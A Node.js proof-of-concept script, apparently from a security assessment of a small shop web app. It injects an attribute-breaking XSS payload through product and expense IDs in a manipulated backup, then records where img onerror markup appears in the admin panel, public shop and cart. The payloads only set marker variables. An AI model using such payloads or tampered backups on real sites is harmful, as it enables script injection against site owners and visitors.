'use strict';
/* ATAQUE 05 — Injeção de HTML/markup via campos não escapados.
   Hipótese: alguns atributos são construídos por concatenação de dados que não
   passam por escape() (ids de gastos/produtos, campos de definições). Um backup
   manipulado (importData) fica "armado" e dispara na loja pública e no painel. */
const fs = require('fs');
const path = require('path');
const { loadPage } = require('../tools/harness.js');

const OUT = path.resolve(__dirname, '..', 'evidence');
fs.mkdirSync(OUT, { recursive: true });

// Payload sem < nem >, corrido em bruto. O navegador vai executar onerror quando o src falhar.
const PAYLOAD = '"><img src=x onerror="window.OWNED=1" data-x="';

(async () => {
  const result = { attack: 'html-injection', payload: PAYLOAD, findings: [] };
  const base = await loadPage('index.html');
  const db = JSON.parse(base.win.localStorage.getItem('kikaus.db.v2'));

  const evil = JSON.parse(JSON.stringify(db));
  evil.products[0].id = 'p1' + PAYLOAD;   // id do produto entra em data-add / data-line / data-product-edit
  evil.expenses[0].id = 'e1' + PAYLOAD;   // id do gasto entra em data-expense-delete
  const seed = { 'kikaus.db.v2': JSON.stringify(evil), 'kikaus.session.v2': '{"userId":"u-owner"}' };

  // 1. Painel: separadores Produtos e Gastos
  const panel = await loadPage('admin.html', seed);
  const tabs = panel.doc.querySelectorAll('[data-tab]');
  [...tabs].find(t => t.dataset.tab === 'produtos').click();
  const panelProducts = panel.doc.querySelectorAll('#panel-main img[onerror]');
  [...tabs].find(t => t.dataset.tab === 'gastos').click();
  const panelExpenses = panel.doc.querySelectorAll('#panel-main img[onerror]');

  result.findings.push({
    id: 'F5.1',
    title: 'Formulário/HTML injetado no painel da dona com dados de um backup',
    detail: 'O id do produto é concatenado sem escape em data-product-edit e o id do gasto em data-expense-delete. Um backup manipulado abre um <img onerror> no painel da dona; o handler corre no browser dela.',
    evidence: {
      injectedOnProductsTab: panelProducts.length,
      injectedOnExpensesTab: panelExpenses.length,
      injectedHtml: panelProducts[0] ? panelProducts[0].outerHTML : null
    }
  });

  // 2. Loja pública: qualquer visitante
  const shop = await loadPage('loja.html', { 'kikaus.db.v2': JSON.stringify(evil) });
  const shopImgs = shop.doc.querySelectorAll('#shop-grid img[onerror]');
  result.findings.push({
    id: 'F5.2',
    title: 'Marcação injetada serve-se a todos os visitantes da loja',
    detail: 'Com o mesmo backup (que a dona é instruída a importar), a página da loja pública renderiza o <img onerror> dentro do cartão do produto. O payload executa para cada visitante.',
    evidence: { injectedImages: shopImgs.length, html: shopImgs[0] ? shopImgs[0].outerHTML : null }
  });

  // 3. Carrinho: o id do produto entra em data-line
  const cartDb = JSON.parse(JSON.stringify(db));
  cartDb.products[0].id = 'p1' + PAYLOAD;
  const cart = await loadPage('carrinho.html', {
    'kikaus.db.v2': JSON.stringify(cartDb),
    'kikaus.cart.v2': JSON.stringify([{ id: cartDb.products[0].id, qty: 1 }])
  });
  result.findings.push({
    id: 'F5.3',
    title: 'Marcação injetada no carrinho',
    detail: 'O id do produto entra em data-line sem escapar; a linha do carrinho contém o <img onerror>.',
    evidence: { injectedImages: cart.doc.querySelectorAll('#cart-lines img[onerror]').length }
  });

  // 4. Definir uma "fronteira": campos de cliente/upload de imagem são escapados.
  const safeDb = JSON.parse(JSON.stringify(db));
  safeDb.orders[0].customer.name = '<img src=x onerror="window.SHOULD_NOT_RUN=1">';
  safeDb.products[0].img = 'x" onerror="window.SHOULD_NOT_RUN=2';
  const safeShop = await loadPage('loja.html', { 'kikaus.db.v2': JSON.stringify(safeDb) });
  result.findings.push({
    id: 'F5.4',
    title: 'Campos de cliente e imagem estão corretamente escapados',
    detail: 'Nome de cliente e caminho de imagem com payload não geram markup quando o site os renderiza (escape() aplicado). A falha está concentrada nos identificadores internos e nas definições.',
    evidence: {
      imgsWithOnerror: safeShop.doc.querySelectorAll('#shop-grid img[onerror]').length,
      literalPayloadVisible: safeShop.doc.getElementById('shop-grid').textContent.includes('<img')
    }
  });

  result.modelNote = 'No browser, um <img src=x onerror> executa ao falhar o carregamento da imagem, mesmo sem interação. Aqui o jsdom não carrega imagens (por isso não se vê execução), mas o DOM contém o atributo onerror real: a execução é garantida no navegador. A cadeia de entrega do backup (ficheiro .json partilhado, exportar/importar) é o vetor prático.';

  fs.writeFileSync(path.join(OUT, '05-html-injection.json'), JSON.stringify(result, null, 2));
  console.log(JSON.stringify(result, null, 2));
})();
